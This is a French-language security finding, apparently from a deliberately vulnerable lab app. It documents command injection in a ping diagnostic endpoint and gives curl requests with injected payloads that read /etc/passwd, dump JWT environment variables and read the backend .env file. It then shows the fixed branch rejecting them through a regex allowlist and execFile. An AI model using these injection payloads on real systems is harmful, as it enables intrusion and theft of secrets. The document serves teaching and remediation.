# VULN-04 — Command Injection sur l'outil de diagnostic

**Endpoint :** `POST /api/diagnostic/ping`
**Fichier vulnérable :** `backend/src/routes/diagnostic.ts`

## A. Exfiltration du fichier `/etc/passwd`

### Payload

```
127.0.0.1; cat /etc/passwd
```

### Requête

```http
POST /api/diagnostic/ping HTTP/1.1
Host: localhost:4000
Authorization: Bearer <USER1_TOKEN>
Content-Type: application/json

{ "host": "127.0.0.1; cat /etc/passwd" }
```

```bash
curl -i -X POST http://localhost:4000/api/diagnostic/ping \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"host":"127.0.0.1; cat /etc/passwd"}'
```

### Réponse vulnérable

```http
HTTP/1.1 200 OK

{
  "command": "ping -c 1 127.0.0.1; cat /etc/passwd",
  "output": "PING 127.0.0.1 (127.0.0.1): 56 data bytes\n64 bytes from 127.0.0.1: icmp_seq=0 ttl=64 time=0.057 ms\n\n--- 127.0.0.1 ping statistics ---\n1 packets transmitted, 1 packets received, 0.0% packet loss\nround-trip min/avg/max/stddev = 0.057/0.057/0.057/0.000 ms\n##\n# User Database\n#\nnobody:*:-2:-2:Unprivileged User:/var/empty:/usr/bin/false\nroot:*:0:0:System Administrator:/var/root:/bin/sh\ndaemon:*:1:1:System Services:/var/root:/usr/bin/false\n_uucp:*:4:4:Unix to Unix Copy Protocol:/var/spool/uucp:/usr/sbin/uucico\n...",
  "error": "",
  "stderr": ""
}
```

## B. Exfiltration de variables d'environnement

```bash
curl -X POST http://localhost:4000/api/diagnostic/ping \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"host":"127.0.0.1; env | grep -i jwt"}'
```

→ Retourne `JWT_SECRET=...` si défini en env.

## C. Lecture du `.env` backend

```bash
curl -X POST http://localhost:4000/api/diagnostic/ping \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"host":"127.0.0.1; cat backend/.env"}'
```

## Réponse sécurisée (branche `secure`)

```bash
curl -i -X POST http://localhost:4000/api/diagnostic/ping \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"host":"127.0.0.1; cat /etc/passwd"}'
```

```http
HTTP/1.1 400 Bad Request

{ "message": "Invalid host" }
```

→ La regex `^[a-zA-Z0-9._-]{1,253}$` rejette tout caractère shell. De plus, `execFile` ne lance plus de shell : même si la regex était contournée, `;` et `&&` seraient passés littéralement à la commande `ping` qui rejetterait l'argument.

Test légitime :
```bash
curl -X POST http://localhost:4000/api/diagnostic/ping \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"host":"127.0.0.1"}'
# → { "ok": true, "output": "PING 127.0.0.1 ..." }
```

## Capture (optionnel)

> `screenshots/vuln-04-cmdinj-etc-passwd.png`.
